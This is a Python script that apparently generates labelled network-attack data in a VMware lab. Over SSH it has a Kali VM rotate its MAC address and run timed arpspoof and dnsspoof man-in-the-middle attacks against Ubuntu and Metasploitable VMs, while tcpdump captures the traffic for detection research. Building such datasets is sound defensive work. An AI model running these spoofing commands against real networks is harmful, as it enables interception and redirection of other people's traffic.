#!/usr/bin/env python3
"""Host-side VMware 4-session lab capture orchestrator (runs locally, NOT in Colab).

Automates multi-session ARP/DNS spoofing capture across Ubuntu (victim/capture),
Kali (attacker with per-session MAC rotation on sessions 2..4), and Metasploitable
(target/gateway) via SSH/SCP + tshark.

Example:
    python scripts/capture_lab_ssh.py \
        --ubuntu-ip 192.168.56.101 --kali-ip 192.168.56.102 --meta-ip 192.168.56.103 \
        --ubuntu-user ubuntu --kali-user kali --iface eth0 --sessions 4
"""

from __future__ import annotations

import argparse
import json
import random
import shlex
import shutil
import subprocess
import time
from pathlib import Path
from typing import List, Optional


TSHARK_FIELDS: List[str] = [
    "frame.time_epoch",
    "frame.len",
    "eth.src",
    "eth.dst",
    "ip.src",
    "ip.dst",
    "ip.proto",
    "ip.ttl",
    "arp.opcode",
    "arp.isgratuitous",
    "arp.src.hw_mac",
    "arp.src.proto_ipv4",
    "arp.dst.proto_ipv4",
    "tcp.srcport",
    "tcp.dstport",
    "tcp.flags",
    "tcp.len",
    "udp.srcport",
    "udp.dstport",
    "udp.length",
    "dns.qry.type",
    "dns.flags.response",
    "dns.count.answers",
]


def _ssh_base_args(ssh_key: Optional[str]) -> List[str]:
    args = [
        "ssh",
        "-o", "StrictHostKeyChecking=accept-new",
        "-o", "BatchMode=yes",
        "-o", "ConnectTimeout=15",
    ]
    if ssh_key:
        args.extend(["-i", ssh_key])
    return args


def _scp_base_args(ssh_key: Optional[str]) -> List[str]:
    args = [
        "scp",
        "-o", "StrictHostKeyChecking=accept-new",
        "-o", "BatchMode=yes",
        "-o", "ConnectTimeout=15",
    ]
    if ssh_key:
        args.extend(["-i", ssh_key])
    return args


def run_ssh(
    user: str,
    host: str,
    remote_cmd: str,
    ssh_key: Optional[str] = None,
    dry_run: bool = False,
    check: bool = True,
) -> subprocess.CompletedProcess | None:
    cmd = _ssh_base_args(ssh_key) + [f"{user}@{host}", remote_cmd]
    print(f"  [SSH {user}@{host}] {remote_cmd}", flush=True)
    if dry_run:
        return None
    return subprocess.run(cmd, check=check, text=True, capture_output=True)


def run_scp_from(
    user: str,
    host: str,
    remote_path: str,
    local_path: Path,
    ssh_key: Optional[str] = None,
    dry_run: bool = False,
) -> None:
    cmd = _scp_base_args(ssh_key) + [f"{user}@{host}:{remote_path}", str(local_path)]
    print(f"  [SCP] {user}@{host}:{remote_path} -> {local_path}", flush=True)
    if dry_run:
        return
    subprocess.run(cmd, check=True)


def generate_rotated_mac(session_idx: int) -> str:
    """Generate a locally-administered unicast MAC address distinct per session."""
    rng = random.Random(202600 + session_idx)
    octets = [0x02, 0x42, session_idx & 0xFF, rng.randint(1, 254), rng.randint(1, 254), rng.randint(1, 254)]
    return ":".join(f"{b:02x}" for b in octets)


def export_pcap_to_csv(pcap_path: Path, csv_path: Path, dry_run: bool = False) -> None:
    tshark_bin = shutil.which("tshark") or "tshark"
    cmd = [
        tshark_bin,
        "-r", str(pcap_path),
        "-T", "fields",
        "-E", "header=y",
        "-E", "separator=,",
        "-E", "quote=d",
        "-E", "occurrence=f",
    ]
    for field in TSHARK_FIELDS:
        cmd.extend(["-e", field])

    print(f"  [TSHARK] {pcap_path.name} -> {csv_path.name} ({len(TSHARK_FIELDS)} fields)", flush=True)
    if dry_run:
        return
    with open(csv_path, "w", encoding="utf-8", newline="") as out_f:
        subprocess.run(cmd, stdout=out_f, check=True)


def run_session(session_idx: int, args: argparse.Namespace) -> None:
    out_dir = Path(args.out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    remote_pcap = f"/tmp/session_{session_idx}.pcap"
    local_pcap = out_dir / f"session_{session_idx}.pcap"
    local_csv = out_dir / f"session_{session_idx}_raw.csv"
    truth_path = out_dir / f"session_{session_idx}_truth.json"

    print(f"\n{'='*65}\n[SESSION {session_idx}/{args.sessions}] Starting lab capture\n{'='*65}", flush=True)

    rotated_mac: Optional[str] = None
    if session_idx >= 2:
        rotated_mac = generate_rotated_mac(session_idx)
        mac_cmd = (
            f"sudo ip link set dev {shlex.quote(args.iface)} down && "
            f"sudo ip link set dev {shlex.quote(args.iface)} address {rotated_mac} && "
            f"sudo ip link set dev {shlex.quote(args.iface)} up && "
            f"sleep 2"
        )
        run_ssh(args.kali_user, args.kali_ip, mac_cmd, args.ssh_key, args.dry_run)

    # Enable IP forwarding on Kali so MitM traffic flows cleanly without dropping
    run_ssh(args.kali_user, args.kali_ip, "sudo sysctl -w net.ipv4.ip_forward=1 >/dev/null", args.ssh_key, args.dry_run, check=False)

    # Start tcpdump and mixed benign traffic (curl, ping, dig) on Ubuntu victim
    tcpdump_cmd = (
        f"sudo rm -f {remote_pcap} && "
        f"nohup sudo tcpdump -i {shlex.quote(args.iface)} -w {remote_pcap} -U "
        f"</dev/null >/tmp/tcpdump_s{session_idx}.log 2>&1 & echo $! > /tmp/tcpdump_s{session_idx}.pid"
    )
    run_ssh(args.ubuntu_user, args.ubuntu_ip, tcpdump_cmd, args.ssh_key, args.dry_run)

    benign_loop = (
        f"nohup bash -c 'while true; do "
        f"ping -c 2 -W 1 {shlex.quote(args.meta_ip)} >/dev/null 2>&1; "
        f"curl -s -m 2 http://{shlex.quote(args.meta_ip)}/ >/dev/null 2>&1; "
        f"dig +time=1 +tries=1 @{shlex.quote(args.meta_ip)} example.local >/dev/null 2>&1; "
        f"sleep 1; done' </dev/null >/dev/null 2>&1 & echo $! > /tmp/benign_s{session_idx}.pid"
    )
    run_ssh(args.ubuntu_user, args.ubuntu_ip, benign_loop, args.ssh_key, args.dry_run)

    session_start = time.time()
    attack_windows = []

    try:
        # Phase 1: Initial benign baseline
        print(f"  [Phase 1] Benign baseline ({args.benign_sec}s)...", flush=True)
        if not args.dry_run:
            time.sleep(args.benign_sec)

        # Phase 2: Timed arpspoof window
        arp_start = time.time()
        arp_cmd = (
            f"nohup sudo arpspoof -i {shlex.quote(args.iface)} -t {shlex.quote(args.ubuntu_ip)} {shlex.quote(args.meta_ip)} "
            f"</dev/null >/tmp/arpspoof1_s{session_idx}.log 2>&1 & "
            f"nohup sudo arpspoof -i {shlex.quote(args.iface)} -t {shlex.quote(args.meta_ip)} {shlex.quote(args.ubuntu_ip)} "
            f"</dev/null >/tmp/arpspoof2_s{session_idx}.log 2>&1 &"
        )
        run_ssh(args.kali_user, args.kali_ip, arp_cmd, args.ssh_key, args.dry_run)
        print(f"  [Phase 2] Running arpspoof ({args.arp_sec}s)...", flush=True)
        if not args.dry_run:
            time.sleep(args.arp_sec)
        run_ssh(args.kali_user, args.kali_ip, "sudo pkill -f arpspoof || true", args.ssh_key, args.dry_run, check=False)
        arp_end = time.time()
        attack_windows.append(
            {"attack_type": "arpspoof", "start_epoch": round(arp_start, 3), "end_epoch": round(arp_end, 3)}
        )

        # Phase 3: Inter-attack benign cooldown
        print(f"  [Phase 3] Benign cooldown ({args.cooldown_sec}s)...", flush=True)
        if not args.dry_run:
            time.sleep(args.cooldown_sec)

        # Phase 4: Timed arpspoof + dnsspoof window
        arp_dns_start = time.time()
        dns_hosts_cmd = f"echo '{args.kali_ip} example.local' | sudo tee /tmp/dnsspoof_hosts.txt >/dev/null"
        run_ssh(args.kali_user, args.kali_ip, dns_hosts_cmd, args.ssh_key, args.dry_run)
        arp_dns_cmd = (
            f"nohup sudo arpspoof -i {shlex.quote(args.iface)} -t {shlex.quote(args.ubuntu_ip)} {shlex.quote(args.meta_ip)} "
            f"</dev/null >/tmp/arpspoof3_s{session_idx}.log 2>&1 & "
            f"nohup sudo arpspoof -i {shlex.quote(args.iface)} -t {shlex.quote(args.meta_ip)} {shlex.quote(args.ubuntu_ip)} "
            f"</dev/null >/tmp/arpspoof4_s{session_idx}.log 2>&1 & "
            f"nohup sudo dnsspoof -i {shlex.quote(args.iface)} -f /tmp/dnsspoof_hosts.txt "
            f"</dev/null >/tmp/dnsspoof_s{session_idx}.log 2>&1 &"
        )
        run_ssh(args.kali_user, args.kali_ip, arp_dns_cmd, args.ssh_key, args.dry_run)
        print(f"  [Phase 4] Running arpspoof + dnsspoof ({args.arp_dns_sec}s)...", flush=True)
        if not args.dry_run:
            time.sleep(args.arp_dns_sec)
        run_ssh(
            args.kali_user,
            args.kali_ip,
            "sudo pkill -f dnsspoof || true; sudo pkill -f arpspoof || true",
            args.ssh_key,
            args.dry_run,
            check=False,
        )
        arp_dns_end = time.time()
        attack_windows.append(
            {
                "attack_type": "arpspoof_dnsspoof",
                "start_epoch": round(arp_dns_start, 3),
                "end_epoch": round(arp_dns_end, 3),
            }
        )

        # Phase 5: Trailing benign window
        print(f"  [Phase 5] Trailing benign window ({args.cooldown_sec}s)...", flush=True)
        if not args.dry_run:
            time.sleep(args.cooldown_sec)
    finally:
        # Always stop attacks, benign traffic, and tcpdump cleanly
        run_ssh(
            args.kali_user,
            args.kali_ip,
            "sudo pkill -f dnsspoof || true; sudo pkill -f arpspoof || true",
            args.ssh_key,
            args.dry_run,
            check=False,
        )
        stop_ubuntu = (
            f"kill $(cat /tmp/benign_s{session_idx}.pid 2>/dev/null) 2>/dev/null || true; "
            f"sudo kill -INT $(cat /tmp/tcpdump_s{session_idx}.pid 2>/dev/null) 2>/dev/null || "
            f"sudo pkill -INT tcpdump || true; sleep 2"
        )
        run_ssh(args.ubuntu_user, args.ubuntu_ip, stop_ubuntu, args.ssh_key, args.dry_run, check=False)

    session_end = time.time()

    truth = {
        "session_id": int(session_idx),
        "iface": args.iface,
        "ubuntu_ip": args.ubuntu_ip,
        "kali_ip": args.kali_ip,
        "meta_ip": args.meta_ip,
        "kali_mac_rotated": rotated_mac is not None,
        "kali_mac_address": rotated_mac,
        "session_start_epoch": round(session_start, 3),
        "session_end_epoch": round(session_end, 3),
        "boundary_cooldown_sec_recommended": 5.0,
        "attack_windows": attack_windows,
    }
    with open(truth_path, "w", encoding="utf-8") as f:
        json.dump(truth, f, indent=2)
    print(f"  [TRUTH] Wrote {truth_path}", flush=True)

    run_scp_from(args.ubuntu_user, args.ubuntu_ip, remote_pcap, local_pcap, args.ssh_key, args.dry_run)
    export_pcap_to_csv(local_pcap, local_csv, dry_run=args.dry_run)
    print(f"  [DONE] Session {session_idx} exported to {local_csv}", flush=True)


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="Orchestrate 4-session VMware MitM lab capture via SSH/SCP.")
    p.add_argument("--ubuntu-ip", required=True, help="Ubuntu victim/capture VM IP address.")
    p.add_argument("--kali-ip", required=True, help="Kali attacker VM IP address.")
    p.add_argument("--meta-ip", required=True, help="Metasploitable target/gateway VM IP address.")
    p.add_argument("--ubuntu-user", default="ubuntu", help="SSH username for Ubuntu VM.")
    p.add_argument("--kali-user", default="kali", help="SSH username for Kali VM.")
    p.add_argument("--iface", default="eth0", help="Network interface for capture & spoofing.")
    p.add_argument("--sessions", type=int, default=4, help="Number of independent sessions to capture.")
    p.add_argument("--out-dir", default="data/lab_sessions", help="Output directory for PCAPs, CSVs, and truth JSONs.")
    p.add_argument("--ssh-key", default=None, help="Optional path to SSH private key.")
    p.add_argument("--benign-sec", type=int, default=60, help="Initial benign baseline duration (s).")
    p.add_argument("--arp-sec", type=int, default=60, help="arpspoof window duration (s).")
    p.add_argument("--cooldown-sec", type=int, default=30, help="Benign cooldown duration between attacks (s).")
    p.add_argument("--arp-dns-sec", type=int, default=60, help="arpspoof + dnsspoof window duration (s).")
    p.add_argument("--dry-run", action="store_true", help="Print all SSH/SCP/tshark commands without executing.")
    return p.parse_args()


def main() -> None:
    args = parse_args()
    for s_idx in range(1, args.sessions + 1):
        run_session(s_idx, args)
    print(f"\n[ALL DONE] Captured {args.sessions} lab sessions into {Path(args.out_dir).resolve()}", flush=True)


if __name__ == "__main__":
    main()
